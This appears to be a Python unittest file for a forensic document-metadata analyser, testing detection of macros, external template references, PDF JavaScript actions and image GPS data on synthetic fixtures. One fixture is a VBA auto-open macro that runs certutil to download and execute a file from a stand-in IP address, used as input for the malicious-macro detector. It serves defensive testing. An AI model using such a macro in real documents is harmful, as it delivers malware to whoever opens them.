"""Document metadata specialist through API -> runner -> engine on SYNTHETIC fixtures (tests/fixtures/docfix.py). FIXTURE-based: real engine, runner, authorization, audit and report;
synthetic evidence bytes; no real document and no reference tool (exiftool/qpdf) is involved."""
import sys
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parent), str(Path(__file__).resolve().parents[1]), str(Path(__file__).resolve().parents[1] / "fixtures")]
import cfbfix as CF  # noqa: E402
import docfix as D  # noqa: E402
import test_engine_investigate as _ti  # noqa: E402
from argus_core.engine.report import verify_report  # noqa: E402


class Documents(_ti.Investigate):
    def _go(self, *blobs):
        self.start()
        evs = [self.upload(b, f"item{i}.bin") for i, b in enumerate(blobs)]
        rid = self.investigate(*evs)
        self.assertEqual(rid.status_code, 202, rid.text)
        rid = rid.json()["id"]
        done = self.runner().run_request(rid)
        ts = self.tasks_of(rid)
        self.assertEqual(done["status"], "completed", {n: (t["state"], t.get("error_code"), t.get("error_message")) for n, t in ts.items() if t["state"] not in ("completed", "cancelled")})
        rep = self.call("GET", f"/v1/engine/requests/{rid}/report", "alice").json()
        self.assertTrue(verify_report(rep))
        return ts, rep

    def test_docx_pdf_and_jpeg_in_one_request(self):
        docx = D.ooxml("docx", core={"dc:creator": "alice", "dcterms:created": "2024-01-01T10:00:00Z", "dcterms:modified": "2024-01-02T10:00:00Z"}, macro=True,
                       rels=[("attachedTemplate", "https://example.test/t.dotm?token=SECRET")])
        pdf = D.pdf({"Author": "x", "CreationDate": "D:20240102030405Z"}, b"/OpenAction << /S /JavaScript /JS (x) >>")
        jpg = D.jpeg(gps=(30.0444, 31.2357))
        ts, rep = self._go(docx, pdf, jpg)
        kinds = {i: ts[f"e{i}.classify"]["result"]["result"]["output"]["evidence_type"] for i in range(3)}
        self.assertEqual(kinds, {0: "office_document", 1: "pdf", 2: "image"})
        self.assertEqual([ts[f"e{i}.docmeta"]["state"] for i in range(3)], ["completed"] * 3)
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["image_gps_present", "ooxml_external_reference", "ooxml_macro_project", "pdf_active_content"])
        ext = next(f for f in rep["findings"] if f["rule"] == "ooxml_external_reference")
        self.assertEqual(ext["severity"], "high")
        self.assertNotIn("SECRET", repr(rep))                                                  # query string never reaches the report
        macro = next(f for f in rep["findings"] if f["rule"] == "ooxml_macro_project")
        self.assertEqual(macro["severity"], "high")                                            # macro in a package that does not declare a macro-enabled type
        tl = [e for e in rep["timeline"] if e["kind"].startswith("doc.")]
        self.assertEqual(len(tl), 3)                                                           # docx created+modified, pdf created; EXIF time has no zone, so none

    def test_ooxml_macro_source_is_read(self):
        src = 'Attribute VB_Name = "Module1"\r\nSub Workbook_Open()\r\n  Shell "cmd /c certutil -urlcache -f http://198.51.100.7/x x.exe"\r\nEnd Sub\r\n'
        xlsm = D.ooxml("xlsx", macro=CF.build(CF.vba_project([("Module1", src)], prefix="")), ct_extra='<Override ContentType="application/vnd.ms-excel.sheet.macroEnabled.main+xml"/>')
        _, rep = self._go(xlsm)
        self.assertEqual(sorted(f["rule"] for f in rep["findings"] if f["rule"]), ["ole_vba_autoexec", "ole_vba_suspicious_calls", "ooxml_macro_project"])
        auto = next(f for f in rep["findings"] if f["rule"] == "ole_vba_autoexec")
        self.assertEqual((auto["severity"], auto["basis"][0]["locator"]), ("high", "vbaProject.bin module Module1"))
        macro = next(f for f in rep["findings"] if f["rule"] == "ooxml_macro_project")
        self.assertEqual(macro["severity"], "medium")
        self.assertIn("The macro source was read, never run.", macro["detail"])

    def test_a_clean_document_yields_no_findings_and_non_documents_skip_the_task(self):
        ts, rep = self._go(D.ooxml("xlsx", core={"dc:creator": "carol"}), b"plain text that is not any supported evidence type\n")
        self.assertEqual((ts["e0.docmeta"]["state"], ts["e1.docmeta"]["state"]), ("completed", "cancelled"))
        self.assertEqual([f for f in rep["findings"] if f["rule"]], [])


if __name__ == "__main__":
    unittest.main()
